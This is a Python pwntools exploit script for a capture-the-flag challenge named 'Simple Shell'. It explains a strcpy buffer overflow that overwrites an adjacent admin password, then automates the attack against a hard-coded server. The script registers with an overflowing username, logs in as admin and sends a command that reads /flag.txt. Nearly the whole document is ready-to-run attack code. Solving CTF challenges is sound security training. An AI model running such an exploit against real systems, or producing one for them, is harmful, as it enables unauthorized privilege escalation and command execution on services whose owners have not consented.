#!/usr/bin/env python3
"""
Exploit for "Simple Shell" CTF challenge.

Vulnerability:
  register_user() reads up to 32 bytes into a local username[32] buffer via
  fgets(username, sizeof(struct User)=32, stdin), then does:
      strcpy(user.username, username);
  user.username is only 16 bytes wide.  In BSS the layout is:
      user.password   [+0  .. +15]
      user.username   [+16 .. +31]   <- destination of strcpy
      admin.password  [+32 .. +47]   <- immediately follows
      admin.username  [+48 .. +63]
  So providing a username longer than 15 chars lets us write past
  user.username into admin.password with fully-controlled bytes.

Exploit steps:
  1. Register with username = b"A"*16 + b"PWNED"
       strcpy writes: 16 x 'A' into user.username,
                      then "PWNED\x00" into admin.password
  2. Login with username="admin", password="PWNED"
       strcmp(password, admin.password) matches -> is_admin = is_login = true
  3. exec_program: run a shell command to find and print the flag
"""

import sys
import re

try:
    from pwn import *
except ImportError:
    print("pwntools not found; install with: pip install pwntools")
    sys.exit(1)

# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------
DEFAULT_IP   = "140.113.207.245"
DEFAULT_PORT = 30172

KNOWN_PASSWORD = b"PWNED"

# read_string uses fgets(buf, 128) — max 127 chars
FIND_COMMAND = "sleep 1; cat /flag.txt | cat"

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------
def wait_prompt(io, marker=b">"):
    """Read until the prompt marker appears."""
    return io.recvuntil(marker, timeout=10)


def exploit(ip, port):
    context.log_level = "info"

    io = remote(ip, port)

    # ---- Banner ----
    io.recvuntil(b"====================================\n")
    io.recvuntil(b"====================================\n")

    # ------------------------------------------------------------------ #
    # Step 1: Register – overflow user.username into admin.password       #
    # ------------------------------------------------------------------ #
    # Menu prompt: "Enter Your Action\n> "
    wait_prompt(io)
    io.sendline(b"2")                          # option 2: register

    # "You choose to register\n"
    # "Enter your username:\n> "
    wait_prompt(io)
    username_payload = b"A" * 16 + KNOWN_PASSWORD   # 21 bytes total
    io.sendline(username_payload)

    # "Enter your password:\n> "
    wait_prompt(io)
    io.sendline(b"anything")                   # user.password - irrelevant

    io.recvuntil(b"User registered successfully\n")
    log.success("Registered user; admin.password overwritten with %r", KNOWN_PASSWORD)

    # ------------------------------------------------------------------ #
    # Step 2: Login as admin                                               #
    # ------------------------------------------------------------------ #
    wait_prompt(io)
    io.sendline(b"1")                          # option 1: login

    wait_prompt(io)                            # "Enter your username:\n> "
    io.sendline(b"admin")

    wait_prompt(io)                            # "Enter your password:\n> "
    io.sendline(KNOWN_PASSWORD)

    response = io.recvuntil(b"\n", timeout=5)
    if b"Login successful as admin" not in response:
        log.error("Login failed: %r", response)
        io.close()
        sys.exit(1)
    log.success("Logged in as admin!")

    # ------------------------------------------------------------------ #
    # Step 3: Execute command to retrieve flag                             #
    # ------------------------------------------------------------------ #
    wait_prompt(io)
    io.sendline(b"3")                          # option 3: exec

    wait_prompt(io)                            # "Enter your command:\n> "
    io.sendline(FIND_COMMAND.encode())

    # Wait for the menu prompt to return after the command executes
    output = io.recvuntil(b"Enter Your Action", timeout=15)
    output_str = output.decode(errors="replace")

    log.info("Command output:\n%s", output_str)

    # ---- Extract flag ----
    flag_match = re.search(r"\w+\{[a-zA-Z0-9_]+\}", output_str)
    if flag_match:
        print("\n[+] FLAG FOUND:", flag_match.group(0))
    else:
        # Print everything - maybe the format differs
        print("\n[!] Flag pattern not matched. Raw output:\n", output_str)

    io.close()


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------
if __name__ == "__main__":
    ip   = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_IP
    port = int(sys.argv[2]) if len(sys.argv) > 2 else DEFAULT_PORT
    exploit(ip, port)
